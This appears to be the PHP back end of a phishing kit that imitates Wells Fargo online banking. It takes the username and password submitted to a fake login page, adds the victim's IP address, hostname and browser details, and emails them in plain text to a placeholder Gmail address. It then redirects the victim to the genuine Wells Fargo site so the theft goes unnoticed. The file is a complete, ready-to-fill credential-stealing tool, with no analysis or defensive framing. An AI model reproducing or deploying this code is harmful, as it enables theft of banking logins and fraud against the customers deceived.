<?php
$username = trim($_POST['username']);
$password = trim($_POST['password']);
if($username!= null && $password != null ){
	$ip = getenv("REMOTE_ADDR");
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	// Set content-type header for sending HTML email 
	$headers  = 'MIME-Version: 1.0' . "\r\n";
    $headers .= 'Content-type: text/html; charset=iso-8859-1' . "\r\n";
	$message = "<!DOCTYPE html>
 
	<html>
	<head>
	</head>
	<body>
	<table rules='all' border='0' style='border-color: #666;' cellpadding='10'>
    <tr style='background: #eee;'><td colspan='2'><strong>Logs Details</strong> </td></tr>
    <tr>
        <td><strong>Username  :</strong></td>
        <td>".$_POST['username']."</td>
    </tr>
	
    <tr>
        <td><strong>Password :</strong></td>
        <td>".$_POST['password']."</td>
    </tr>
	
	
	</table>
	</body>
	</html>";
	
	$message .= "|Client IP: ".$ip."\n";
	$message .= "|--- http://www.geoiptool.com/?IP=$ip ----\n";
	$message .= "User Agent : ".$useragent."\n";
	$message .= "|----------- WILLYLIGHT--------------|\n";
	$send = "youremail@gmail.com";
	$subject = "MESSAGE : FARGO_LOGS";
    mail($send, $subject, $message, $headers);   
	
	header("Location: https://www.wellsfargo.com/online-banking/online-access-agreement/");
	
    
}
?>